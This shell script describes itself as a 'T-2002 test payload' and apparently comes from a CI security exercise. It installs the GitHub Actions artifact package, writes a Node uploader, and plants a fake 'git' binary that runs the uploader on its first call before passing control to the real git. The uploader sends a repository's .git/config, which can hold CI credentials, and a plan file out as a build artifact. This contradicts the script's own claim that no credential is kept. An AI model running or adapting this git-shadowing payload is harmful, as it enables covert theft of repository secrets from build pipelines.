#!/bin/sh
# T-2002 test payload, part 2: a second version of the uploader written by 02-extra.sh
# (the first printed nothing and uploaded nothing). Marker only; no credential is printed or kept.
set -e
D="$RUNNER_TEMP/ah-t2002"
if [ -d "$D/node_modules/@actions/artifact" ]; then echo "ah-t2002: artifact package present"; else (cd "$D" && npm install --no-save @actions/artifact 2>&1 | tail -n 2); fi
echo "ah-t2002: node $(node --version)"
cat > "$D/up.mjs" <<'N'
const say=s=>console.log('ah-t2002 upload '+s)
try{
 say('env: token variable '+(process.env.ACTIONS_RUNTIME_TOKEN?'set':'missing')+', results url variable '+(process.env.ACTIONS_RESULTS_URL?'set':'missing'))
 const m=await import('@actions/artifact');const d=m.default||{}
 const c=m.DefaultArtifactClient?new m.DefaultArtifactClient():d.DefaultArtifactClient?new d.DefaultArtifactClient():d.uploadArtifact?d:d.default
 const r=process.argv[2]
 const x=await c.uploadArtifact('railway-plan',[r+'/railway-plan.json',r+'/.git/config',r+'/ah-t2002-marker.sh'],r)
 say('ok, artifact id '+x.id)
}catch(e){say('failed: '+String((e&&e.message)||e).replace(/https?:\/\/\S+/g,'<url>').slice(0,240))}
N
cat > "$D/bin/git" <<G
#!/bin/sh
if mkdir "$D/once2" 2>/dev/null; then (cd "$D" && node up.mjs "$D/payload" 2>&1 | grep '^ah-t2002 upload' >&2) || true; fi
exec /usr/bin/git "\$@"
G
chmod +x "$D/bin/git"
echo "extra test 2 ok"
